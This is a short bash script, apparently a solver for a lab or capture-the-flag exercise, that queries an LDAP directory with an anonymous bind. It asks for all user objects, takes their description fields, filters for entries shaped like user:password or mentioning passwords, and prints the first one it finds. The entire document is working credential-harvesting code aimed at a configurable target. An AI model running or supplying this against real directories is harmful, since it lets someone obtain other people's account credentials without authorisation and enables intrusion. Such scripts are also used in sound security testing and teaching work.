#!/bin/bash

TARGET="${1:-${LDAP_TARGET:-directory.carmichael.lab}}"
BASE_DN="dc=carmichael,dc=local"

# Query every user object regardless of schema: inetOrgPerson (OpenLDAP),
# person, or objectClass=user / sAMAccountName (Active Directory style)
# and flag descriptions that look like a credential (password/pass/
# credential/pwd keywords, or already shaped as user:password)
RESULT=$(ldapsearch -x -H "ldap://${TARGET}" \
    -b "${BASE_DN}" \
    "(|(objectClass=inetOrgPerson)(objectClass=person)(objectClass=user)(sAMAccountName=*))" \
    description 2>/dev/null \
    | grep "^description:" \
    | sed 's/^description: //' \
    | grep -iE 'password|credential|pwd|pass|^[a-zA-Z0-9_.-]+:[^ ]+$' \
    | grep -E '^[a-zA-Z0-9_.-]+:[^ ]+$' \
    | head -n1)

echo "${RESULT}"
